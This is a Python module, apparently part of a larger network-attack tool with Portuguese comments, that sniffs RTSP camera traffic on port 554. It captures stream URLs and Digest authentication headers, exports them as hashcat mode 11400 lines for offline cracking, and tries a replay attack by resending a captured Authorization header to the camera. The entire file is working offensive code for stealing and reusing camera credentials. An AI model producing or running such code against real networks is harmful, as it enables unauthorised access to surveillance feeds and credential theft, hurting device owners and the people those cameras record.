"""Sniffer passivo de RTSP: extrai URL e Digest, exporta hashcat 11400 e testa replay."""
import os
import re
import socket
import threading
import time

from scapy.all import Ether, IP, TCP, sniff

from . import config

REQ = re.compile(rb"(DESCRIBE|OPTIONS|SETUP|PLAY|TEARDOWN)\s+(rtsp://\S+)")
AUTH = re.compile(
    rb"(?i)authorization:\s*digest\s+(.*?)\r\n")
DESAFIO = re.compile(
    rb"(?i)www-authenticate:\s*digest\s+(.*?)\r\n")


def _campos(bloco):
    out = {}
    for chave in ("username", "realm", "nonce", "uri", "response",
                  "cnonce", "nc", "qop", "algorithm"):
        m = re.search(chave.encode() + rb'\s*=\s*"?([^",\r\n]+)"?', bloco, re.I)
        if m:
            out[chave] = m.group(1).decode(errors="ignore")
    return out


class RtspSniffer:
    def __init__(self, engine):
        self.e = engine
        self.ativo = False
        self.capturas = []
        self._pendente = {}

    def start(self):
        if self.ativo:
            return
        self.ativo = True
        threading.Thread(target=self._loop, daemon=True).start()
        self.e.log("Sniffer RTSP ligado.")

    def stop(self):
        self.ativo = False
        self.e.log("Sniffer RTSP desligado.")

    def _loop(self):
        try:
            sniff(iface=self.e.iface, filter="tcp port 554", prn=self._cb,
                  store=False, promisc=False,
                  stop_filter=lambda _p: not self.ativo or self.e.stop)
        except Exception as ex:
            self.e.log(f"Sniffer RTSP falhou: {ex}")
            self.ativo = False

    def _cb(self, p):
        try:
            if TCP not in p or IP not in p:
                return
            dados = bytes(p[TCP].payload)
            if not dados:
                return
            origem = p[IP].src
            m = REQ.search(dados)
            if m:
                self._pendente[origem] = m.group(2).decode(errors="ignore")
            d = DESAFIO.search(dados)
            if d:
                c = _campos(d.group(1))
                if c.get("nonce"):
                    self._pendente[origem + "#desafio"] = c
            a = AUTH.search(dados)
            if a:
                c = _campos(a.group(1))
                url = c.get("uri") or self._pendente.get(origem, "")
                if url.startswith("rtsp://"):
                    self._registrar(origem, url, c, a.group(1).decode(errors="ignore"))
        except Exception:
            pass

    def _registrar(self, ip, url, campos, bruto):
        for cap in self.capturas:
            if cap["url"] == url and cap["campos"].get("response") == campos.get("response"):
                return
        with self.e.lock:
            d = self.e.devices.get(ip)
            nome = d.nome if d else ip
        cap = {"ts": time.time(), "ip": ip, "host": nome, "url": url,
               "campos": campos, "bruto": bruto, "replay": None}
        self.capturas.append(cap)
        del self.capturas[:-200]
        self.e.log(f"RTSP capturado de {ip}: {url}")

    def linha_hash(self, cap):
        c = cap["campos"]
        return (f'{c.get("username", "")}:{c.get("realm", "")}:DESCRIBE:'
                f'{c.get("uri", "")}:{c.get("nonce", "")}:'
                f'{c.get("cnonce", "")}:{c.get("nc", "")}:'
                f'{c.get("qop", "")}:{c.get("response", "")}')

    def exportar(self, indice):
        os.makedirs(config.PASTA_PCAP, exist_ok=True)
        destino = os.path.join(config.PASTA_PCAP,
                               time.strftime("digest-%Y%m%d-%H%M%S.hash"))
        with open(destino, "w", encoding="utf-8") as f:
            for cap in self.capturas:
                f.write(self.linha_hash(cap) + "\n")
        return destino

    def testar_replay(self, cap):
        """Reapresenta o mesmo header. Alguns firmwares aceitam o nonce."""
        try:
            host = cap["url"].split("@")[-1].split("/")[0]
            ip, _, porta = host.partition(":")
            porta = int(porta or 554)
            pedido = (f"DESCRIBE {cap['campos'].get('uri', cap['url'])} RTSP/1.0\r\n"
                      f"CSeq: 1\r\nUser-Agent: VeniceCut\r\n"
                      f"Authorization: Digest {cap['bruto'].strip()}\r\n\r\n")
            with socket.create_connection((ip, porta), 3) as s:
                s.settimeout(3)
                s.sendall(pedido.encode())
                resposta = s.recv(2048).decode(errors="ignore")
            ok = resposta.startswith("RTSP/1.0 200") or " 200 " in resposta[:40]
            cap["replay"] = ok
            self.e.log(f"Replay em {ip}: {'aceito' if ok else 'recusado'}")
            return ok
        except Exception as ex:
            cap["replay"] = False
            self.e.log(f"Replay falhou: {ex}")
            return False